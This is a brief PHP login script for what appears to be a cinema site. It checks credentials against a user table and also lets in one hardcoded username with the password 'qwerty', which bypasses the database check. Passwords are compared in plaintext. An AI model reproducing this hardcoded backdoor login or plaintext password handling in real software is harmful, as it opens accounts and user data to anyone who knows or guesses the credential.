<?php require 'ui.php';
$u=$_POST['nombre_usuario']??'';
if(($u==='P4NCHOG4MES'&&($_POST['contrasena']??'')==='qwerty')||q('SELECT COUNT(*) FROM cinepolis_usuarios WHERE nombre_usuario=? AND contrasena=?',[$u,$_POST['contrasena']??''])->fetchColumn()){$_SESSION['cine_user']=$u;header('Location: index.php');}
else header('Location: login.php?error=1');
